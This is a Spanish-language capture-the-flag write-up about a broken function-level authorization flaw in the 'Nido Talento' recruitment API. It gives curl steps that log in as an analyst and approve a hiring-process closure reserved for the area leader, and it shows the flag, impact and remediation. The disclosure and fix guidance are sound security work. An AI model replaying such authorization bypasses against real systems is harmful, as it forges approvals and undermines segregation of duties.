# Nido Talento 1.0.0 — Broken Function-Level Authorization en `POST /v1/procesos/{codigo}/aprobacion`: la analista aprueba el cierre del proceso que solo debe decidir el líder del área

## 01 Resumen

En la API de procesos de selección de **Nido Talento**, la política del negocio separa las funciones: el **analista** arma la terna y la somete a aprobación (`POST /v1/procesos/{codigo}/envio-aprobacion`), mientras que el **cierre de la vacante lo decide el líder del área** (o la coordinación/administración de Nido Talento) mediante `POST /v1/procesos/{codigo}/aprobacion` (ver `openapi.yaml`, descripción de la operación: «Según la política del negocio, el cierre lo decide el líder del área (o la coordinación de Nido Talento)»).

El defecto está en la autorización del endpoint de decisión: el servidor resuelve el rol del solicitante por su participación en el proceso (`rol_en_proceso`) y acepta la decisión de **cualquier rol participante distinto de `observador`**, en lugar de exigir el rol facultado para cerrar (`lider` del área del proceso o `administrador`). Con la cuenta entregada de **analista** `ana.marulanda@nidotalento.test` (`US-001`, sede Pereira) aprobé el cierre del proceso `NT-2026-0142`, que estaba `en_aprobacion` a la espera de la decisión de su líder `Jorge Cárdenas`. La respuesta `200` generó el acta de cierre con `rol_que_autorizo: "analista"` y la `nota_auditoria` que contiene la marca: `VDP{73rn4_c13rr3_4pr0b4d0}`.

## 02 Pasos para reproducir

Base de la copia del grupo: `https://af4e44a6c0a3.vpd.do` (máquina prendida en el reto).

1. **Abrir sesión** con la cuenta de analista entregada:

```bash
curl -sS -X POST https://af4e44a6c0a3.vpd.do/v1/sesion \
  -H 'Content-Type: application/json' \
  -d '{"correo":"ana.marulanda@nidotalento.test","clave":"NidoTalento2026"}'
```

Respuesta: token de portador y cuenta `{"id":"US-001","nombre":"Ana Marulanda","cargo":"analista","sede":"Pereira"}`.

2. **Listar mis procesos** (`GET /v1/procesos`). Aparece `NT-2026-0142` («Auxiliar de nómina», sede Pereira) en estado `en_aprobacion` con `rol_en_proceso: "analista"`. También aparece `NT-2026-0130` en `en_aprobacion` con `rol_en_proceso: "observador"` (proceso de otra analista, Diana Pineda, y de otra líder, Marcela Tobón).

3. **Ver el detalle y la bitácora** de `NT-2026-0142` (`GET /v1/procesos/NT-2026-0142` y `/bitacora`): confirma `tema_sometida: true`, `cierre.aprobado: false`, analista `Ana Marulanda`, líder `Jorge Cárdenas`, y el movimiento `envio_aprobacion` del 2026-12-09 («La terna se somete a la decisión del área.»). Es decir, el proceso está pendiente de la decisión del líder.

4. **Enviar la decisión de cierre como analista** (rol que no debe decidir el cierre):

```bash
curl -sS -X POST https://af4e44a6c0a3.vpd.do/v1/procesos/NT-2026-0142/aprobacion \
  -H "Authorization: Bearer <token de Ana Marulanda>" \
  -H 'Content-Type: application/json' \
  -d '{"decision":"aprobar","comentario":"Cierre registrado conforme a la revisión del área."}'
```

El servidor responde **`200 OK`**:

```json
{
  "codigo": "NT-2026-0142",
  "estado": "aprobado",
  "movimiento": {
    "fecha": "2026-12-20T11:11:03-05:00",
    "tipo": "cierre_decidido",
    "descripcion": "El cierre del proceso queda aprobado.",
    "autoriza": "analista",
    "usuario": "Ana Marulanda"
  },
  "acta": {
    "codigo": "NT-2026-0142",
    "sello": "NT-CIERRE-0142",
    "decidido_por": {"nombre": "Ana Marulanda", "cargo": "analista"},
    "rol_que_autorizo": "analista",
    "nota_auditoria": "Radicado de auditoría del evento: VDP{73rn4_c13rr3_4pr0b4d0}. Acta de cierre emitida por la coordinación de Nido Talento. Uso interno del evento."
  }
}
```

**Control negativo (demuestra que el filtro compara participación, no facultad):** con el mismo token de analista, `POST /v1/procesos/NT-2026-0130/aprobacion` (donde figuro como `observador`) responde `403 {"error":{"codigo":"rol_insuficiente","mensaje":"No tienes el rol que decide el cierre de este proceso."}}`. El servidor sí valida algo, pero su condición es «el rol de participación no es observador» y deja pasar al `analista`, que tampoco está facultado para decidir el cierre.

## 03 Impacto

- **Ruido de segregación de funciones (CWE-269 / CWE-285 / CWE-862):** el analista que propone la terna puede además aprobar su propio cierre, eliminando el control de cuatro ojos que la política exige. Cualquier proceso `en_aprobacion` donde el atacante tenga rol `analista` puede cerrarse sin que el líder del área decida.
- **Decisión de contratación y acta de cierre fraudulentas:** se emite un acta `aprobado`, se fija el sello `NT-CIERRE-####`, se registra como decidido por el analista y se cambia el estado del proceso a `aprobado`, dejando la contratación «formalmente» cerrada, con trazabilidad falsificada en la bitácora y en la nota de auditoría.
- **Alcance:** afecta a procesos en `en_aprobacion` de la sede del analista (p. ej. `NT-2026-0142`). El alcance se limita a los procesos donde el atacante participa con un rol distinto de observador; no permite leer procesos ajenos (404) ni cerrar procesos donde solo es observador (403).

## 04 Remediación sugerida

1. **Autorizar por facultad, no por participación:** en `POST /v1/procesos/{codigo}/aprobacion`, calcular el rol exigido para la transición (`lider` del área del proceso o `administrador`/coordinación) y contrastarlo con el rol efectivo de la cuenta **para ese proceso** (`rol_en_proceso == "lider"` del área del proceso, o cargo `administrador`). Si el rol es `analista` u `observador`, responder `403 rol_insuficiente` aun cuando la cuenta participe en el proceso.
2. **Separar decisión de sometimiento:** no reutilizar el mismo identificador de rol (`analista`) como autorización del cierre. El analista solo debe poder ejecutar `envio-aprobacion`; la decisión `aprobar`/`devolver` debe ser exclusiva de `lider` (de la misma área) o coordinación.
3. **Fijar `rol_que_autorizo` desde el servidor** con el rol efectivo validado (nunca tomado del estado de participación sin comprobar la facultad) y rechazar cualquier cierre en el que `rol_que_autorizo == analista`.
4. **Pruebas de verificación:** (a) `POST /aprobacion` como `analista` sobre un proceso `en_aprobacion` → `403`; (b) como `observador` → `403`; (c) como `lider` del área del proceso → `200` con acta `rol_que_autorizo: "lider"`; (d) como `administrador` → `200`. Añadir un test de regresión que recorra todos los roles y compruebe que solo `lider`/`administrador` pueden cambiar `en_aprobacion → aprobado`.

## 05 Referencias

- Challenge `ch7` — Reto 06 «Cierre sin firma: Nido Talento», `https://ctf.vdp.do/vdp/challenges/7`.
- `openapi.yaml` de Nido Talento: `POST /v1/procesos/{codigo}/aprobacion` («el cierre lo decide el líder del área (o la coordinación de Nido Talento)») y `GET /v1/procesos/{codigo}/acta`.
- OWASP Top 10 2021 — A01: Broken Access Control; CWE-285 (Improper Authorization), CWE-862 (Missing Authorization), CWE-269 (Improper Privilege Management).
- OWASP ASVS v4.0 — V4.1 (Function Level Access Control) y V4.2 (Operation Level Access Control).
